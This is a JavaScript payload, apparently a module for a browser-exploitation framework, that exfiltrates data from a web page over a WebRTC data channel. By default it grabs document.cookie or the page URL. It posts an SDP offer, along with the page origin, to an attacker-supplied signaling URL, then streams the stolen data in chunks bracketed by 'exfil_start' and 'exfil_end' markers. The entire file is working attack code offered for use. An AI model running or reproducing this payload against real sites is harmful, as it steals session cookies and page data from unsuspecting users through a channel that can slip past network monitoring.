// Exfiltrate data via WebRTC data channels
(async function(args, report) {
  var stunServer = (args && args.stun_server) || '';
  var turnServer = (args && args.turn_server) || '';
  var turnUser = (args && args.turn_user) || '';
  var turnPass = (args && args.turn_pass) || '';
  var data = (args && args.data) || (document.cookie || 'url=' + window.location.href);
  var signalingUrl = (args && args.signaling_url) || '';
  var timeout = (args && args.timeout) || 15000;

  if (typeof RTCPeerConnection === 'undefined') {
    return { success: false, error: 'WebRTC not supported' };
  }

  var iceServers = [];
  if (stunServer) {
    iceServers.push({ urls: stunServer });
  }
  if (turnServer) {
    var turnConfig = { urls: turnServer };
    if (turnUser) turnConfig.username = turnUser;
    if (turnPass) turnConfig.credential = turnPass;
    iceServers.push(turnConfig);
  }

  var config = {
    iceServers: iceServers.length > 0 ? iceServers : [{ urls: 'stun:stun.nextcloud.com:443' }]
  };

  var pc = new RTCPeerConnection(config);
  var channel = pc.createDataChannel('exfil', {
    ordered: true,
    maxRetransmits: 10
  });

  var bytesSent = 0;
  var connected = false;
  var channelOpen = false;

  return new Promise(function(resolve) {
    var timeoutId = setTimeout(function() {
      try { pc.close(); } catch(e) {}
      resolve({
        success: false,
        error: 'Connection timeout',
        bytesSent: bytesSent,
        timestamp: Date.now()
      });
    }, timeout);

    pc.onicecandidate = function(e) {
      if (e.candidate === null && signalingUrl) {
        var offer = pc.localDescription;

        var xhr = new XMLHttpRequest();
        xhr.open('POST', signalingUrl, true);
        xhr.setRequestHeader('Content-Type', 'application/json');
        xhr.onload = function() {
          if (xhr.status === 200) {
            try {
              var answer = JSON.parse(xhr.responseText);
              pc.setRemoteDescription(new RTCSessionDescription(answer));
            } catch(e) {}
          }
        };
        xhr.send(JSON.stringify({
          type: 'offer',
          sdp: offer.sdp,
          origin: window.location.origin
        }));
      }
    };

    pc.oniceconnectionstatechange = function() {
      connected = (pc.iceConnectionState === 'connected' || pc.iceConnectionState === 'completed');
    };

    channel.onopen = function() {
      channelOpen = true;

      var maxChunk = 16000;
      var offset = 0;
      var totalLength = data.length;

      var header = JSON.stringify({
        type: 'exfil_start',
        totalLength: totalLength,
        origin: window.location.origin,
        url: window.location.href,
        timestamp: Date.now()
      });
      try {
        channel.send(header);
      } catch(e) {}

      function sendNext() {
        if (offset >= totalLength) {
          try {
            channel.send(JSON.stringify({ type: 'exfil_end', bytesSent: bytesSent }));
          } catch(e) {}

          clearTimeout(timeoutId);

          setTimeout(function() {
            try { pc.close(); } catch(e) {}
          }, 1000);

          resolve({
            success: true,
            bytesSent: bytesSent,
            data_length: totalLength,
            chunks: Math.ceil(totalLength / maxChunk),
            timestamp: Date.now()
          });
          return;
        }

        if (channel.bufferedAmount > maxChunk * 4) {
          setTimeout(sendNext, 100);
          return;
        }

        var chunk = data.substring(offset, offset + maxChunk);
        try {
          channel.send(chunk);
          bytesSent += chunk.length;
          offset += maxChunk;
        } catch(e) {
          setTimeout(sendNext, 200);
          return;
        }

        if (offset < totalLength) {
          setTimeout(sendNext, 0);
        } else {
          sendNext();
        }
      }

      sendNext();
    };

    channel.onerror = function(e) {
      clearTimeout(timeoutId);
      try { pc.close(); } catch(ex) {}
      resolve({
        success: false,
        error: 'Data channel error',
        bytesSent: bytesSent,
        timestamp: Date.now()
      });
    };

    pc.createOffer().then(function(offer) {
      return pc.setLocalDescription(offer);
    }).then(function() {
      if (!signalingUrl) {
        clearTimeout(timeoutId);
        resolve({
          success: true,
          offer: {
            type: pc.localDescription.type,
            sdp: pc.localDescription.sdp
          },
          note: 'No signaling URL provided. SDP offer generated for manual exchange.',
          data_length: data.length,
          timestamp: Date.now()
        });
      }
    }).catch(function(e) {
      clearTimeout(timeoutId);
      try { pc.close(); } catch(ex) {}
      resolve({
        success: false,
        error: 'Offer creation failed: ' + e.message,
        timestamp: Date.now()
      });
    });
  });
})
